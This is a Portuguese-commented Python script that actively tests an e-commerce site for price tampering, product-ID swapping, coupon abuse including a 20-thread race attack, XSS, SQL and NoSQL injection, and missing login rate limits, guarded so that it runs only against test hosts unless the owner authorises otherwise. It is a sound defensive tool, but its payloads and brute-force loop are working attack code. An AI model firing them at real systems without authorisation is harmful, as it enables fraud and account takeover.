#!/usr/bin/env python3
"""
MODO C — Teste ativo de golpes de regra de negócio e injeção.

Ataca DE VERDADE (mandando requisições) um site em AMBIENTE DE TESTE para confirmar:
  1. preco            — servidor aceita preço/quantidade adulterados no checkout?
  2. troca_de_produto — dá para mandar o ID de um produto barato e levar o caro?
  3. cupom_falso      — servidor aceita cupom inventado?
  4. cupom_repetido   — o mesmo cupom aplicado várias vezes acumula desconto?
  5. cupom_corrida    — cupom de uso único usado N vezes em requisições simultâneas?
  6. injecao          — script (XSS), SQL e NoSQL injection nos campos de formulário/login
  7. limite_de_tentativas — login aceita dezenas de tentativas seguidas sem bloquear?

Só usa a biblioteca padrão do Python (não precisa instalar nada).

Uso:
    python3 testar-ataques.py --modelo > ficha-de-teste.json     # gera ficha de exemplo
    python3 testar-ataques.py --ficha ficha-de-teste.json --simular  # mostra o que faria, sem enviar
    python3 testar-ataques.py --ficha ficha-de-teste.json            # executa
    python3 testar-ataques.py --ficha f.json --somente cupom_corrida,injecao

TRAVA DE SEGURANÇA: só roda contra endereços que parecem de teste (localhost,
staging, homolog, dev, preview, sandbox...). Para qualquer outro endereço exige
--autorizo-producao <host-exato>, que o agente SÓ pode passar depois de o dono
do sistema confirmar por escrito na conversa.
"""

import argparse
import json
import re
import secrets
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

# ---------------------------------------------------------------- trava de ambiente

ENDERECOS_LOCAIS = {"localhost", "127.0.0.1", "0.0.0.0", "::1"}
PALAVRAS_DE_AMBIENTE_DE_TESTE = (
    "staging", "stage", "stg", "homolog", "homologacao", "hml", "test", "teste",
    "testing", "dev", "desenvolvimento", "preview", "sandbox", "qa", "demo",
)


def endereco_parece_de_teste(host: str) -> bool:
    host = host.lower()
    if host in ENDERECOS_LOCAIS or host.endswith((".local", ".test", ".localhost")):
        return True
    if re.match(r"^(10|192\.168|172\.(1[6-9]|2\d|3[01]))\.", host):
        return True
    pedacos = re.split(r"[.\-]", host)
    return any(p in PALAVRAS_DE_AMBIENTE_DE_TESTE for p in pedacos)


# ---------------------------------------------------------------- envio de requisições

class Enviador:
    def __init__(self, base_url, cabecalhos, formato_padrao, maximo_de_requisicoes, simular, pausa):
        self.base_url = base_url.rstrip("/")
        self.cabecalhos = cabecalhos or {}
        self.formato_padrao = formato_padrao
        self.maximo = maximo_de_requisicoes
        self.simular = simular
        self.pausa = pausa
        self.contador = 0
        self.trava = threading.Lock()

    def enviar(self, metodo, caminho, corpo=None, formato=None, cabecalhos_extra=None):
        with self.trava:
            if self.contador >= self.maximo:
                raise RuntimeError(f"limite de {self.maximo} requisições atingido (use --max-requisicoes)")
            self.contador += 1
        formato = formato or self.formato_padrao
        url = caminho if caminho.startswith("http") else self.base_url + caminho
        cabecalhos = {"User-Agent": "cybersecurity-hacker-modo-c/1.0", **self.cabecalhos, **(cabecalhos_extra or {})}
        dados = None
        if corpo is not None and metodo.upper() != "GET":
            if formato == "form":
                dados = urllib.parse.urlencode(achatar_para_formulario(corpo)).encode()
                cabecalhos.setdefault("Content-Type", "application/x-www-form-urlencoded")
            else:
                dados = json.dumps(corpo).encode()
                cabecalhos.setdefault("Content-Type", "application/json")
        elif corpo is not None:
            url += ("&" if "?" in url else "?") + urllib.parse.urlencode(achatar_para_formulario(corpo))

        if self.simular:
            print(f"  [simulação] {metodo.upper()} {url}  corpo={json.dumps(corpo, ensure_ascii=False)[:200]}")
            return {"status": 0, "texto": "", "json": None, "simulado": True}

        pedido = urllib.request.Request(url, data=dados, method=metodo.upper(), headers=cabecalhos)
        try:
            with urllib.request.urlopen(pedido, timeout=20) as resposta:
                status, texto = resposta.status, resposta.read(200_000).decode("utf-8", "replace")
        except urllib.error.HTTPError as erro:
            status, texto = erro.code, erro.read(200_000).decode("utf-8", "replace")
        except Exception as erro:  # rede, timeout, DNS
            return {"status": -1, "texto": str(erro), "json": None}
        finally:
            if self.pausa:
                time.sleep(self.pausa)
        try:
            corpo_json = json.loads(texto)
        except ValueError:
            corpo_json = None
        return {"status": status, "texto": texto, "json": corpo_json}


def achatar_para_formulario(corpo):
    if not isinstance(corpo, dict):
        return {}
    return {k: (json.dumps(v) if isinstance(v, (dict, list)) else v) for k, v in corpo.items()}


def preencher_modelo(modelo, valores):
    """Troca {{CHAVE}} pelos valores. Se a string inteira é o marcador, usa o valor cru (número, dict)."""
    if isinstance(modelo, dict):
        return {k: preencher_modelo(v, valores) for k, v in modelo.items()}
    if isinstance(modelo, list):
        return [preencher_modelo(v, valores) for v in modelo]
    if isinstance(modelo, str):
        inteiro = re.fullmatch(r"\{\{(\w+)\}\}", modelo)
        if inteiro and inteiro.group(1) in valores:
            return valores[inteiro.group(1)]
        return re.sub(r"\{\{(\w+)\}\}", lambda m: str(valores.get(m.group(1), m.group(0))), modelo)
    return modelo


def trocar_campo(corpo, caminho_do_campo, valor):
    """Troca um campo (caminho tipo 'itens.0.preco') por um valor, numa cópia do corpo."""
    copia = json.loads(json.dumps(corpo))
    alvo, partes = copia, caminho_do_campo.split(".")
    for parte in partes[:-1]:
        alvo = alvo[int(parte)] if isinstance(alvo, list) else alvo.setdefault(parte, {})
    ultima = partes[-1]
    if isinstance(alvo, list):
        alvo[int(ultima)] = valor
    else:
        alvo[ultima] = valor
    return copia


def ler_campo(dados, caminho_do_campo):
    if dados is None or not caminho_do_campo:
        return None
    atual = dados
    for parte in caminho_do_campo.split("."):
        try:
            atual = atual[int(parte)] if isinstance(atual, list) else atual[parte]
        except (KeyError, IndexError, ValueError, TypeError):
            return None
    try:
        return float(str(atual).replace(",", "."))
    except (TypeError, ValueError):
        return None


def mascarar(texto, limite=300):
    texto = re.sub(r"[A-Za-z0-9_\-]{28,}", lambda m: m.group(0)[:6] + "****" + m.group(0)[-4:], texto or "")
    texto = re.sub(r"\s+", " ", texto)
    return texto[:limite]


def deu_certo(resposta):
    return 200 <= resposta["status"] < 300


PALAVRAS_DE_RECUSA = re.compile(
    r"inv[aá]lid|invalid|n[aã]o encontrad|not found|expirad|expired|n[aã]o permitid|not allowed|"
    r"unauthori|forbidden|erro|error|negad|denied|recusad|rejected", re.I)


# ---------------------------------------------------------------- testes

def resultado(teste, veredito, severidade, explicacao, evidencias):
    return {"teste": teste, "veredito": veredito, "severidade": severidade,
            "explicacao": explicacao, "evidencias": evidencias}


def testar_preco(enviador, cfg):
    corpo_base = cfg["corpo"]
    preco_real = float(cfg["preco_real"])
    campo_total = cfg.get("campo_total_resposta")
    valores_falsos = cfg.get("valores_falsos", [1, 0.01, 0, -1])
    achados, evidencias = [], []
    campos = [(c, valores_falsos) for c in cfg.get("campos_de_preco", [])]
    campos += [(c, cfg.get("quantidades_falsas", [-1, 0, 0.5])) for c in cfg.get("campos_de_quantidade", [])]
    for campo, valores in campos:
        for valor in valores:
            corpo = trocar_campo(corpo_base, campo, valor)
            r = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo, cfg.get("formato"))
            if r.get("simulado"):
                continue
            total = ler_campo(r["json"], campo_total)
            linha = {"campo": campo, "valor_enviado": valor, "status": r["status"],
                     "total_na_resposta": total, "trecho": mascarar(r["texto"])}
            evidencias.append(linha)
            if not deu_certo(r):
                continue
            if total is not None and total < preco_real - 0.001:
                achados.append(("VULNERAVEL", linha))
            elif total is None:
                achados.append(("SUSPEITO", linha))
    return consolidar(
        "preco", achados, evidencias,
        vulneravel=("CRÍTICO", "O servidor aceitou um preço ou quantidade adulterados e o total caiu. "
                    "Qualquer pessoa pode comprar pagando quanto quiser."),
        suspeito=("ALTO", "O servidor respondeu 'ok' para um preço adulterado, mas a resposta não mostra o total. "
                  "Confirme olhando o pedido criado no painel ou no gateway de pagamento."),
        protegido="O servidor recusou ou ignorou todos os preços adulterados.")


def testar_troca_de_produto(enviador, cfg):
    corpo = trocar_campo(cfg["corpo"], cfg["campo_produto"], cfg["id_produto_barato"])
    r = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo, cfg.get("formato"))
    if r.get("simulado"):
        return resultado("troca_de_produto", "SIMULADO", "-", "", [])
    total = ler_campo(r["json"], cfg.get("campo_total_resposta"))
    entregue = r["texto"].find(str(cfg.get("marca_do_produto_caro", "\0"))) >= 0
    ev = [{"status": r["status"], "total": total, "trecho": mascarar(r["texto"])}]
    if deu_certo(r) and entregue and total is not None and total < float(cfg["preco_real"]) - 0.001:
        return resultado("troca_de_produto", "VULNERAVEL", "CRÍTICO",
                         "Mandando o ID do produto barato, o pedido saiu com o produto caro pelo preço do barato.", ev)
    if not deu_certo(r):
        return resultado("troca_de_produto", "PROTEGIDO", "-", "Troca recusada pelo servidor.", ev)
    if total is not None and total >= float(cfg["preco_real"]) - 0.001:
        return resultado("troca_de_produto", "PROTEGIDO", "-", "O servidor cobrou o preço cheio do produto caro.", ev)
    return resultado("troca_de_produto", "INCONCLUSIVO", "MÉDIO",
                     "O servidor aceitou a troca; confira no pedido criado qual produto foi liberado e por quanto.", ev)


def testar_cupom_falso(enviador, cfg):
    codigos = [f"FALSO{secrets.token_hex(3).upper()}", "TESTE100", "ADMIN", "100OFF", "' OR '1'='1"]
    achados, evidencias = [], []
    total_sem_cupom = cfg.get("total_sem_cupom")
    for codigo in codigos:
        corpo = preencher_modelo(cfg["corpo"], {"CUPOM": codigo, "N": 0})
        r = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo, cfg.get("formato"))
        if r.get("simulado"):
            continue
        total = ler_campo(r["json"], cfg.get("campo_total_resposta"))
        linha = {"cupom": codigo, "status": r["status"], "total": total, "trecho": mascarar(r["texto"])}
        evidencias.append(linha)
        if not deu_certo(r) or PALAVRAS_DE_RECUSA.search(r["texto"]):
            continue
        if total is not None and total_sem_cupom is not None and total < float(total_sem_cupom) - 0.001:
            achados.append(("VULNERAVEL", linha))
        else:
            achados.append(("SUSPEITO", linha))
    return consolidar(
        "cupom_falso", achados, evidencias,
        vulneravel=("CRÍTICO", "Um cupom inventado deu desconto de verdade."),
        suspeito=("MÉDIO", "Um cupom inventado foi respondido como 'ok', sem mensagem de erro. Confira se o desconto entrou."),
        protegido="Todos os cupons inventados foram recusados.")


def testar_cupom_repetido(enviador, cfg):
    repeticoes = int(cfg.get("repeticoes", 5))
    totais, evidencias = [], []
    for i in range(repeticoes):
        corpo = preencher_modelo(cfg["corpo"], {"CUPOM": cfg["cupom_valido"], "N": i})
        r = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo, cfg.get("formato"))
        if r.get("simulado"):
            continue
        total = ler_campo(r["json"], cfg.get("campo_total_resposta"))
        totais.append(total)
        evidencias.append({"tentativa": i + 1, "status": r["status"], "total": total, "trecho": mascarar(r["texto"], 160)})
    numericos = [t for t in totais if t is not None]
    if len(numericos) >= 2 and min(numericos[1:]) < numericos[0] - 0.001:
        return resultado("cupom_repetido", "VULNERAVEL", "CRÍTICO",
                         "Aplicar o mesmo cupom de novo baixou o preço outra vez. O desconto se acumula.", evidencias)
    if len(numericos) >= 2:
        return resultado("cupom_repetido", "PROTEGIDO", "-", "O total ficou igual nas repetições.", evidencias)
    return resultado("cupom_repetido", "INCONCLUSIVO", "MÉDIO",
                     "A resposta não traz o total; confira o carrinho manualmente.", evidencias)


def testar_cupom_corrida(enviador, cfg):
    """Dispara N requisições ao MESMO TEMPO usando um cupom de uso limitado."""
    simultaneas = int(cfg.get("simultaneas", 20))
    limite = int(cfg.get("limite_de_usos", 1))
    respostas = [None] * simultaneas
    largada = threading.Barrier(simultaneas)

    def disparar(indice):
        corpo = preencher_modelo(cfg["corpo"], {"CUPOM": cfg["cupom_uso_unico"], "N": indice})
        try:
            largada.wait(timeout=10)
        except threading.BrokenBarrierError:
            pass
        respostas[indice] = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo, cfg.get("formato"))

    linhas = [threading.Thread(target=disparar, args=(i,)) for i in range(simultaneas)]
    for linha in linhas:
        linha.start()
    for linha in linhas:
        linha.join()
    if any(r and r.get("simulado") for r in respostas):
        return resultado("cupom_corrida", "SIMULADO", "-", "", [])
    aceitas = [r for r in respostas if r and deu_certo(r) and not PALAVRAS_DE_RECUSA.search(r["texto"])]
    evidencias = [{"enviadas": simultaneas, "aceitas": len(aceitas), "limite_de_usos": limite,
                   "status_recebidos": sorted({r["status"] for r in respostas if r})}]
    if len(aceitas) > limite:
        return resultado("cupom_corrida", "VULNERAVEL", "CRÍTICO",
                         f"O cupom podia ser usado {limite} vez(es), mas {len(aceitas)} pedidos simultâneos foram aceitos. "
                         "Quem dispara vários pedidos ao mesmo tempo usa o cupom quantas vezes quiser.", evidencias)
    return resultado("cupom_corrida", "PROTEGIDO", "-",
                     f"Só {len(aceitas)} de {simultaneas} pedidos simultâneos foram aceitos.", evidencias)


ERROS_DE_BANCO = re.compile(
    r"SQL syntax|mysql_|ORA-\d{5}|PostgreSQL.*ERROR|pg_query|SQLite|SQLSTATE|syntax error at or near|"
    r"unterminated quoted string|Unclosed quotation mark|MongoError|CastError|\$where", re.I)
CHAVES_DE_SESSAO = re.compile(r'"(access_token|token|jwt|session|sessionId|refresh_token|id_token)"\s*:', re.I)


def testar_injecao(enviador, cfg):
    marca = "chx" + secrets.token_hex(4)
    xss = [f'"><script>alert("{marca}")</script>', f"<img src=x onerror=alert('{marca}')>",
           f"javascript:alert('{marca}')"]
    sql = ["' OR '1'='1' -- ", "admin'-- ", "\" OR \"\"=\"", "1' AND SLEEP(0)-- "]
    nosql = [{"$ne": None}, {"$gt": ""}]
    campos = cfg["campos"]
    eh_login = bool(cfg.get("eh_login", False))
    valores_normais = cfg.get("valores_normais", {})
    achados, evidencias = [], []

    corpo_base = preencher_modelo(cfg["corpo"], valores_normais)
    referencia = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo_base, cfg.get("formato"))
    if referencia.get("simulado"):
        referencia = {"status": 401, "texto": ""}

    for campo in campos:
        tentativas = [("xss", p) for p in xss] + [("sql", p) for p in sql]
        if (cfg.get("formato") or enviador.formato_padrao) == "json":
            tentativas += [("nosql", p) for p in nosql]
        for tipo, carga in tentativas:
            corpo = trocar_campo(corpo_base, campo, carga)
            r = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo, cfg.get("formato"))
            if r.get("simulado"):
                continue
            linha = {"campo": campo, "tipo": tipo, "carga": carga, "status": r["status"], "trecho": mascarar(r["texto"], 200)}
            if tipo == "xss" and isinstance(carga, str) and carga in r["texto"]:
                achados.append(("VULNERAVEL", {**linha, "motivo": "script devolvido na página sem ser neutralizado (XSS refletido)"}))
            elif ERROS_DE_BANCO.search(r["texto"]):
                achados.append(("VULNERAVEL", {**linha, "motivo": "mensagem de erro do banco de dados vazou — a carga chegou na consulta"}))
            elif eh_login and tipo in ("sql", "nosql") and deu_certo(r) and not deu_certo(referencia) \
                    and CHAVES_DE_SESSAO.search(r["texto"]):
                achados.append(("VULNERAVEL", {**linha, "motivo": "login aceito sem senha certa (bypass de autenticação)"}))
            elif r["status"] >= 500:
                achados.append(("SUSPEITO", {**linha, "motivo": "servidor quebrou (erro 500) com a carga — tratar entrada"}))
            evidencias.append(linha)
    return consolidar(
        "injecao", achados, evidencias[:12],
        vulneravel=("CRÍTICO", "Um texto malicioso digitado no formulário foi executado ou chegou no banco de dados."),
        suspeito=("ALTO", "O servidor travou com texto malicioso. Não prova a invasão, mas mostra que a entrada não é tratada."),
        protegido="Nenhuma carga foi refletida, nenhum erro de banco vazou e nenhum login foi burlado. "
                  "Isso cobre XSS REFLETIDO; XSS ARMAZENADO (comentário que aparece para outros) precisa de conferência na página onde o dado é exibido.")


def testar_limite_de_tentativas(enviador, cfg):
    tentativas = int(cfg.get("tentativas", 30))
    status, bloqueou = [], False
    for i in range(tentativas):
        corpo = preencher_modelo(cfg["corpo"], {"SENHA": f"senha-errada-{i}-{secrets.token_hex(2)}", "N": i})
        r = enviador.enviar(cfg.get("metodo", "POST"), cfg["caminho"], corpo, cfg.get("formato"))
        if r.get("simulado"):
            continue
        status.append(r["status"])
        if r["status"] == 429 or re.search(r"too many|muitas tentativas|tente novamente em|captcha|bloquead|locked", r["texto"], re.I):
            bloqueou = True
            break
    ev = [{"tentativas_feitas": len(status), "status_recebidos": sorted(set(status))}]
    if not status:
        return resultado("limite_de_tentativas", "SIMULADO", "-", "", ev)
    if bloqueou:
        return resultado("limite_de_tentativas", "PROTEGIDO", "-", f"Bloqueou após {len(status)} tentativas.", ev)
    return resultado("limite_de_tentativas", "VULNERAVEL", "ALTO",
                     f"{len(status)} senhas erradas seguidas e nenhum bloqueio. Um robô pode testar milhares de senhas.", ev)


def consolidar(teste, achados, evidencias, vulneravel, suspeito, protegido):
    if any(v == "VULNERAVEL" for v, _ in achados):
        provas = [e for v, e in achados if v == "VULNERAVEL"]
        return resultado(teste, "VULNERAVEL", vulneravel[0], vulneravel[1], provas[:8])
    if any(v == "SUSPEITO" for v, _ in achados):
        provas = [e for v, e in achados if v == "SUSPEITO"]
        return resultado(teste, "SUSPEITO", suspeito[0], suspeito[1], provas[:8])
    if not evidencias:
        return resultado(teste, "SIMULADO", "-", "", [])
    return resultado(teste, "PROTEGIDO", "-", protegido, evidencias[:4])


TESTES = {
    "preco": testar_preco,
    "troca_de_produto": testar_troca_de_produto,
    "cupom_falso": testar_cupom_falso,
    "cupom_repetido": testar_cupom_repetido,
    "cupom_corrida": testar_cupom_corrida,
    "injecao": testar_injecao,
    "limite_de_tentativas": testar_limite_de_tentativas,
}

FICHA_MODELO = {
    "_leia_me": "Preencha com os caminhos REAIS do seu sistema de TESTE. Apague os testes que não se aplicam. "
                "{{CUPOM}}, {{SENHA}} e {{N}} são trocados automaticamente ({{N}} = número da tentativa, útil para criar um carrinho novo a cada envio). "
                "Valores de preço na MESMA unidade da API (se a API usa centavos, 49700 = R$ 497).",
    "base_url": "http://localhost:3000",
    "formato_padrao": "json",
    "cabecalhos": {"Cookie": "cole-aqui-o-cookie-de-um-usuario-de-teste-logado"},
    "testes": {
        "preco": {
            "metodo": "POST", "caminho": "/api/checkout",
            "corpo": {"produto_id": "curso-x", "quantidade": 1, "preco": 497},
            "campos_de_preco": ["preco"], "campos_de_quantidade": ["quantidade"],
            "preco_real": 497, "campo_total_resposta": "pedido.total",
        },
        "troca_de_produto": {
            "metodo": "POST", "caminho": "/api/checkout",
            "corpo": {"produto_id": "curso-x", "price_id": "price_caro"},
            "campo_produto": "price_id", "id_produto_barato": "price_ebook_barato",
            "preco_real": 497, "campo_total_resposta": "pedido.total", "marca_do_produto_caro": "curso-x",
        },
        "cupom_falso": {
            "metodo": "POST", "caminho": "/api/carrinho/cupom",
            "corpo": {"carrinho_id": "carrinho-teste", "codigo": "{{CUPOM}}"},
            "total_sem_cupom": 497, "campo_total_resposta": "carrinho.total",
        },
        "cupom_repetido": {
            "metodo": "POST", "caminho": "/api/carrinho/cupom",
            "corpo": {"carrinho_id": "carrinho-teste", "codigo": "{{CUPOM}}"},
            "cupom_valido": "BLACK50", "repeticoes": 5, "campo_total_resposta": "carrinho.total",
        },
        "cupom_corrida": {
            "metodo": "POST", "caminho": "/api/checkout",
            "corpo": {"produto_id": "curso-x", "codigo": "{{CUPOM}}", "pedido_ref": "corrida-{{N}}"},
            "cupom_uso_unico": "CUPOM-UNICO-TESTE", "limite_de_usos": 1, "simultaneas": 20,
        },
        "injecao": {
            "metodo": "POST", "caminho": "/api/login", "eh_login": True,
            "corpo": {"email": "{{EMAIL}}", "senha": "{{SENHA}}"},
            "valores_normais": {"EMAIL": "naoexiste@teste.com", "SENHA": "senha-errada"},
            "campos": ["email", "senha"],
        },
        "limite_de_tentativas": {
            "metodo": "POST", "caminho": "/api/login",
            "corpo": {"email": "usuario-de-teste@teste.com", "senha": "{{SENHA}}"},
            "tentativas": 30,
        },
    },
}


def escrever_relatorio(resultados, pasta, base_url):
    pasta.mkdir(parents=True, exist_ok=True)
    (pasta / "resultado-modo-c.json").write_text(json.dumps(resultados, ensure_ascii=False, indent=2))
    icone = {"VULNERAVEL": "🔴", "SUSPEITO": "🟡", "PROTEGIDO": "🟢", "INCONCLUSIVO": "⚪", "SIMULADO": "⚪", "ERRO": "⚫"}
    linhas = [f"# Modo C — Testes ativos\n", f"Alvo: `{base_url}`  ", f"Data: {time.strftime('%Y-%m-%d %H:%M')}\n",
              "| Teste | Resultado | Severidade | O que significa |", "|---|---|---|---|"]
    for r in resultados:
        linhas.append(f"| {r['teste']} | {icone.get(r['veredito'], '')} {r['veredito']} | {r['severidade']} | {r['explicacao']} |")
    linhas.append("\n## Evidências\n")
    for r in resultados:
        linhas.append(f"### {r['teste']} — {r['veredito']}\n```json\n{json.dumps(r['evidencias'], ensure_ascii=False, indent=2)[:3000]}\n```\n")
    (pasta / "resultado-modo-c.md").write_text("\n".join(linhas))
    return pasta / "resultado-modo-c.md"


def main():
    p = argparse.ArgumentParser(description="MODO C — testes ativos (só ambiente de teste)")
    p.add_argument("--ficha", help="arquivo JSON com a ficha de teste")
    p.add_argument("--modelo", action="store_true", help="imprime uma ficha de exemplo")
    p.add_argument("--simular", action="store_true", help="mostra as requisições sem enviar")
    p.add_argument("--somente", help="lista de testes separados por vírgula")
    p.add_argument("--saida", default="relatorio-seguranca-modo-c", help="pasta do relatório")
    p.add_argument("--max-requisicoes", type=int, default=300)
    p.add_argument("--pausa", type=float, default=0.0, help="segundos entre requisições sequenciais")
    p.add_argument("--autorizo-producao", metavar="HOST", help="host exato, só com autorização escrita do dono")
    a = p.parse_args()

    if a.modelo:
        print(json.dumps(FICHA_MODELO, ensure_ascii=False, indent=2))
        return 0
    if not a.ficha:
        p.error("informe --ficha (ou --modelo para gerar uma)")

    ficha = json.loads(Path(a.ficha).read_text())
    base_url = ficha["base_url"]
    host = urllib.parse.urlparse(base_url).hostname or ""
    if not endereco_parece_de_teste(host):
        if a.autorizo_producao != host:
            print(f"⛔ BLOQUEADO: '{host}' não parece ambiente de teste.\n"
                  f"   Estes testes criam pedidos, consomem cupons e disparam alertas.\n"
                  f"   Rode contra staging/localhost. Se o dono AUTORIZOU POR ESCRITO testar este endereço,\n"
                  f"   repita com: --autorizo-producao {host}", file=sys.stderr)
            return 2
        print(f"⚠️  Rodando contra '{host}' com autorização explícita de produção.", file=sys.stderr)

    enviador = Enviador(base_url, ficha.get("cabecalhos"), ficha.get("formato_padrao", "json"),
                        a.max_requisicoes, a.simular, a.pausa)
    escolhidos = a.somente.split(",") if a.somente else list(ficha.get("testes", {}).keys())
    resultados = []
    for nome in escolhidos:
        nome = nome.strip()
        if nome.startswith("_") or nome not in ficha.get("testes", {}):
            continue
        if nome not in TESTES:
            print(f"(ignorando teste desconhecido: {nome})", file=sys.stderr)
            continue
        print(f"▶ {nome}", file=sys.stderr)
        try:
            resultados.append(TESTES[nome](enviador, ficha["testes"][nome]))
        except Exception as erro:
            resultados.append(resultado(nome, "ERRO", "-", f"Falha ao executar: {erro}", []))
    if a.simular:
        print(f"\nSimulação concluída: {enviador.contador} requisições seriam enviadas.")
        return 0
    caminho = escrever_relatorio(resultados, Path(a.saida), base_url)
    for r in resultados:
        print(f"{r['veredito']:<13} {r['severidade']:<8} {r['teste']}")
    print(f"\nRelatório: {caminho.resolve()}")
    return 1 if any(r["veredito"] == "VULNERAVEL" for r in resultados) else 0


if __name__ == "__main__":
    sys.exit(main())
